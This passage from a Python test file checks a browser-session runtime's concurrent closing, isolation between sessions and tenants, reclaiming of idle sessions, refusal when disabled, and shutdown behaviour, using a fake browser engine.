    sid, lease = created["session_id"], created["lease"]
    results = await asyncio.gather(
        *(runtime.close(TENANT, sid, lease) for _ in range(5)), return_exceptions=True
    )
    ok = [r for r in results if not isinstance(r, Exception)]
    assert len(ok) >= 1


async def test_two_sessions_do_not_share_state(runtime: BrowserRuntime) -> None:
    a = await _session(runtime)
    b = await _session(runtime)
    await runtime.navigate(TENANT, a["session_id"], a["lease"], "https://example.com/a")
    observed_b = await runtime.observe(TENANT, b["session_id"], b["lease"])
    assert observed_b.url == "about:blank"


async def test_idle_session_is_reclaimed(settings: Settings, clock: Clock, runtime: BrowserRuntime) -> None:
    created = await _session(runtime)
    clock.advance(settings.browser_session_idle_s + 1)
    with pytest.raises(BrowserSessionClosed):
        await runtime.observe(TENANT, created["session_id"], created["lease"])


async def test_disabled_runtime_refuses_everything(clock: Clock) -> None:
    from weblens.errors import BrowserDisabled

    runtime = BrowserRuntime(
        Settings(browser_agent_enabled=False), adapter=FakeBrowserEngine(), clock=clock
    )
    with pytest.raises(BrowserDisabled):
        await runtime.create_session(TENANT)
    with pytest.raises(BrowserDisabled):
        await runtime.list_sessions(TENANT)


# ============================ shutdown ========================================


async def test_shutdown_closes_every_tenant(runtime: BrowserRuntime) -> None:
    await _session(runtime, TENANT)
    await _session(runtime, VICTIM)
    await runtime.shutdown()
    assert await runtime.list_sessions(VICTIM) == []
    assert runtime._closed is True
